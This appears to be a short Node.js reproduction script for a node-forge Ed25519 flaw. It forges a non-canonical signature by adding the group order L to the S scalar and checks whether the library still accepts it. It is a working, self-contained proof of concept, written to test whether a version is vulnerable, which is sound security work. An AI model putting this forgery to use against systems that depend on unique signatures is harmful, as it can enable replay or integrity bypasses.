// CVE-2026-33895: node-forge Ed25519 verify accepts non-canonical S >= L.
// Signs a message, verifies the valid signature, then adds the group order L to the
// scalar S (second 32 bytes, little-endian) and re-verifies. A vulnerable node-forge
// (<=1.3.3) accepts the S+L variant; a patched one (>=1.4.0) rejects it.
const forge = require("node-forge");

// Ed25519 group order L = 2^252 + 27742317777372353535851937790883648493
const L = (1n << 252n) + 27742317777372353535851937790883648493n;

function leToBig(buf) { let x = 0n; for (let i = buf.length - 1; i >= 0; i--) x = (x << 8n) | BigInt(buf[i]); return x; }
function bigToLe(x, n) { const b = Buffer.alloc(n); for (let i = 0; i < n; i++) { b[i] = Number(x & 0xffn); x >>= 8n; } return b; }

try {
  const kp = forge.pki.ed25519.generateKeyPair();
  const message = Buffer.from("ecclab historical repro", "utf8");
  const sig = forge.pki.ed25519.sign({ message, privateKey: kp.privateKey });
  const sigBuf = Buffer.from(sig);
  const validAccepts = forge.pki.ed25519.verify({ message, signature: sigBuf, publicKey: kp.publicKey });

  const R = sigBuf.subarray(0, 32);
  const S = leToBig(sigBuf.subarray(32, 64));
  const Sprime = S + L; // non-canonical, still < 2^256 so fits 32 bytes
  const forged = Buffer.concat([R, bigToLe(Sprime, 32)]);
  let sPlusLAccepts = false;
  try { sPlusLAccepts = forge.pki.ed25519.verify({ message, signature: forged, publicKey: kp.publicKey }); }
  catch (e) { sPlusLAccepts = false; }

  process.stdout.write(JSON.stringify({ valid_accepts: validAccepts, s_plus_l_accepts: sPlusLAccepts }));
} catch (e) {
  process.stdout.write(JSON.stringify({ error: String(e && e.message || e) }));
  process.exit(3);
}
